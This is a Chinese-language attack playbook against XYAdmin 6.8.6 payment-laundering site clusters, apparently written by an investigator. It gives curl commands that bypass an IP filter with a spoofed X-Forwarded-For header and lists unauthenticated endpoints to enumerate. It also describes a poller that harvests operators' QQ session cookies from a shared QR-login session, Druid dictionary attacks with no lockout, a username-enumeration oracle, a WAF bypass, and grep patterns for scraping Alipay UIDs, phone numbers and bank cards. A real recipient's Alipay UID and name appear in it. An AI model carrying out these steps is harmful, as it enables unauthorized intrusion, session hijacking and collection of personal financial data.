# XYAdmin / XYKJ 6.8.6 —— 国产四方支付（代付/跑分）站群

2026-11 实测。一套代码服务 12+ 子域，每子域 = 一个独立商户（独立库、独立通道、独立 TG 机器人）。
Java/Spring Boot + 若依系前端，路径前缀 `/prod-api/`。

**这个家族的打法顺序：XFF 穿过滤器 → 未鉴权 `/public/*` 抄支付面 → `/web.zip` 抄资金实物 →
QR 登录单例蹲守 → Druid → 最后才是登录口。**

## 0. 指纹

```
前端 /cnf.json            {"title":"登录","version":"6.8.6"}
包名                       com.xy6（后端 controller 包名同）
报错回显类名               com.xy6.controller.alipaylogin.AlipayQrLoginController.getUserid()
请求头                     Visitorid + Timestamp(ms, 与 ?t= 同值) + Scheme
登录                       POST /prod-api/login/{MD5(reverse(字段值拼接)+"@")}
登录 DTO                   {username, password: base64(md5(plain)), googleCode, uuid, safeStr}
旧实例另加                 Authorization + _sign
```

`/cnf.json` 是版本号的正规来源（比猜 banner 快）；`com.xy6` 是搜索引擎找源码的关键词
（曾索引到 `XYKJ/xyadmin`、`xyadmin-web`、`xykj` 三仓，后被运营方删除）。

## 1. ★ XFF 穿透应用层过滤器（全局总闸，先做这一刀）

**症状**：无 token 访问任何非白名单路径回 **HTTP 200** + `{"code":500,"msg":"非法请求"}`。
状态码是 200，body 是 JSON —— 看着像业务错误，实则是应用层 `Filter` 按客户端 IP 拦。
**用状态码差分找墙会漏判，必须看 body。**

三步定位：

```bash
# 1) HEAD 有响应（且无 body）→ 过滤的是方法，不是路径
curl -sk -X HEAD https://xcy.<apex>/prod-api/public/getPayment -i | head -3
# 2) GET 同路径 → 非法请求
curl -sk https://xcy.<apex>/prod-api/public/getPayment
# 3) 加任意 XFF → 200 正常 JSON（127.0.0.1、公网 IP 都行）
curl -sk https://xcy.<apex>/prod-api/public/getPayment -H 'X-Forwarded-For: 127.0.0.1'
```

**一次绕过对整站所有路径同时生效**，之后每条请求都带上它就是该站群的全局前置条件。

**按主机重测，不按产品下结论**：同批 12 子域里 11 个可绕，`qhapp` 已被运营方补掉
（原配方 + XFF 复刻也挡）。单台阴性 ≠ 全站群已修。

**老版本会回显被信任的头**：另一台实例回
`{"code":401,"msg":"参数缺失","data":"127.0.0.1"}` —— `data` 就是你塞进 XFF 的值，
服务端自己承认「我用这个头判来源」。回显即铁证。

## 2. ★ 未鉴权 `/public/*` —— 支付面整片裸奔

```
GET /prod-api/public/getPayment             通道表（每家 10~25 条）
GET /prod-api/public/getAccount/{pay_id}    ★ 通道背后的上游支付商（face_name/server_name）
GET /prod-api/public/getRobot               TG 机器人名（botToken 为 null，登录后才给）
GET /prod-api/public/getNotice              公告全文，含 create_by = 真实用户名
GET /prod-api/public/qrcode                二维码
GET /prod-api/dspay/getAppId                支付宝 AppID
GET /prod-api/dspay/getPayUrl/{id}          订单支付链接（部分租户免鉴权，部分要登录）
```

`getAccount/{id}` 是**比 getPayment 更深的表**：它按 `pay_id` 回上游通道方名称。
实测出 `faceid=1 平台客服/zeroPay`、`faceid=3 启航/ownPay`、`faceid=7 泽源支付/ownPay`。
覆盖面比通道表多（含停用通道），枚举 `id` 0..50 一轮即可。

**公告的 `create_by` 是免费的用户名情报**（实测全为 `zhuyan`）—— 拿去打登录 oracle，
但别把它当登录名断言：实测该值不是登录名，只说明「谁建的这条公告」。

## 3. ★★ QR 扫码登录适配器 = 服务端单例会话 → 零成本蹲守

四条通道各有自己的扫码登录模块，且**多数不需要 init-login**：

```
/api/qq/init-login      /api/qq/get-cookies       QQ 收款号
/api/ysepay/init-login  /api/ysepay/get-cookies   银盛
/api/alipay/init-login  /api/alipay/...           支付宝（要 session userId，外部不通）
付呗同构
```

**判据（关键）**：换一个全新的 `requests.Session()` 直接打 `get-cookies`，返回的 `qrsig`
与之前的会话**完全一致** ⇒ 服务端只有一份登录态，不按用户隔离。

含义：**运营方一扫码登录收款后台，任何人再打一次 get-cookies 就能拿到他们的
`uin` / `skey` / `pSkey`。** 且 `get-cookies` 不覆盖现有会话，可以反复读。

收割器要点：

- 轮询**去重后的独立后端**（同产品 7 个租户可能只对应 5 台后端，`xywd`=`xdp`、`xqh`=`qhapp`）
- 60s 一轮，**不调 init-login**（否则可能冲掉运营方正在扫的码）
- 登录态出现即落 `jsonl`，不要等"完整"
- 长时间空转是正常态 —— 这是蹲守，不是扫描

## 4. ★★ `/web.zip` 里是资金实物，不是前端

同一产品两个部署习惯，包体差分即价值差分：

| 主机 | 大小 | 内容 |
|---|---|---|
| `zzzhhhapi` | 1.5MB / 169 文件 | 纯前端构建 |
| `yhx` | **10.9MB / 351 文件** | 前端 + 支付页面模板 + 商户端 APK |

大包里多出来的目录才是金矿：

```
template/alipay.xlsx   批量代付模板（列名即数据模型）
template/bank.xlsx     批量代付到银行卡
alipay_uid/*.html      支付宝 UID 转账页（pay/uidpay/getuid）
zzm/index.html         支付宝 scheme 二维码生成
a.html                 ★ 模板生成后忘删的订单实例
sfyzq_5.10.apk         商户端
```

**`a.html` 实例（实测原文）**：

```
chatUserId   = 2088152014382460      ← 收款支付宝 UID（16 位，2088 开头）
chatLoginId  = 1xx******xx           ← 收款人支付宝登录手机
displayName  = TK                    ← 收款人显示名
pay_amount   = 99.96
memo         = 390378207             ← 订单号（9 位纯数字）
```

深链格式：`alipays://platformapi/startapp?appId=<AppID>&url=...chatUserId=<UID>&amount=<X>&memo=<订单号>`

**交付价值**：这是受害者资金去向的第一手证据（真实 UID + 收款人名 + 订单号 + 金额），
比任何「疑似资金盘」的推断都硬。

**包内定向 grep（别只看 API 路径）**：

```bash
grep -rhoE '2088[0-9]{12}' . | sort -u        # 支付宝 UID
grep -rhoE '\b1[3-9][0-9]{9}\b' . | sort -u   # 手机号
grep -rhoE '\b6[0-9]{15,18}\b' . | sort -u    # 银行卡
grep -rl 'chatUserId\|alipays://' .           # 支付深链页
```

## 5. Druid 监控台

```
/prod-api/druid/login.html    200
/druid/login.html             根上下文也常部署（302 目标无 /prod-api 前缀即根部署）
```

Druid **无锁定机制**，可以放心跑字典；进去就是 SQL 记录、数据源、Web 会话、URI 统计。
探测时每个租户都打一遍 —— 有的租户没装（500/404），有的装了但只有根路径有。

## 6. 登录 oracle（老实例才有）

旧实例 `/login/{hash}` 免验证码，且用 **safeStr 的两种错法区分安全串有效性**：

```
{"code":500,"msg":"用户不存在呵呵"}   ← safeStr 正确，用户名不存在
{"code":500,"msg":"用户不存在哈"}     ← safeStr 算错，这次判断不算数
```

两个串都要观察：只看到「哈」说明你的签名串没对上，此时「用户不存在」是假阴性。
无速率限制、无锁定（实测 42 个常用名连打不封）。

**但真登录口通常只有 1~2 台**（实测仅 `yhx` / `zzzhhhapi`）；其余租户的 `/prod-api/login`
被 WAF 挡，`/prod-api/Login`（大写 L）能过 WAF 路径规则但应用不认，返回应用层 401 ——
**大小写变体只是过 WAF 的手段，不是登录口存在的证据。**

## 7. 订单号口径

- 9 位纯数字（从 `memo` 实测）
- `getPayUrl/{id}` 只在**部分租户**免鉴权；同一产品不同租户的鉴权配置不一样（`xcy` 免鉴权、`yhx` 要登录）
- 订单是**按租户分库**的：A 租户的订单号拿去 B 租户查，只会得到「订单不存在」，
  不要据此判订单号无效
- `orderNo` 查询响应可能整体加密（`{"encrypted":true}`）

## 8. 站群口径与判据

独立后端 5 套，12 子域映射到它们：

| 子域 | 角色 |
|---|---|
| `xcy` | 代付，10 通道，TG `cygj234_bot` |
| `xsh` | QQ 转 QQ |
| `xywd` = `xdp` | **25 通道**（卧龙/胜站/AMD/付呗/农信/建行原生），TG `ywda131_bot` |
| `xzb` | 支付宝系 |
| `yhx` | 代付，真登录口，`/web.zip` 10.9MB |
| `zzzhhhapi` | 纯 API，无 WAF，真登录口，Druid，`/web.zip` |
| `qhapp` = `xqh` | 已补 XFF 洞 |
| `xns` / `xwf` / `xydl` | 502 |

**判据串**：

```
非法请求        应用层 IP 过滤器（XFF 可穿）
参数缺失        + data 回显 IP = 老实例鉴权拦截器
请重新登录      主站口径
用户不存在呵呵   safeStr 正确
用户不存在哈     safeStr 错误，本次判断作废
```

## 9. Pitfalls

- **别把 200 当没墙**。这个家族的拒绝是 200 + JSON。
- **别用「一个大写路径能过 WAF」推断登录口存在**。要看到应用层语义（用户不存在 / 密码错误）才算。
- **站群扫一遍不等于每台都能打**：运营方逐台加固，必须逐台重测。
- **`getAccount`（不带 id）对所有 pay_id 返空** —— 账号列表只看登录态；带 id 才有上游支付商。
- **源码仓可能在搜索引擎里存在但已被删**（Gitea 404 + git `repo not found` + Wayback 无快照）。
  记录「曾存在 + 已删 + 产品名」本身就是交付内容（证明系统身份），别因为拿不到源码就跳过。
- **QR 收割器空转是正常态**，别因为几小时没数据就 kill；它等的是运营方的一次扫码。

## 10. 同族复用

同一套 `com.xy6` 代码还出现在其他 四方支付/代付 品牌下（子域命名不同，`/prod-api/public/*`、
`/api/qq/get-cookies`、`/cnf.json` 版本号三件套不变）。拿到任意一台就跑：

```
1) /cnf.json 取版本
2) XFF 试 /public/getPayment
3) /web.zip 试下载
4) /prod-api/druid/login.html
5) /api/qq/get-cookies（比对 qrsig 是否跨会话固定）
```
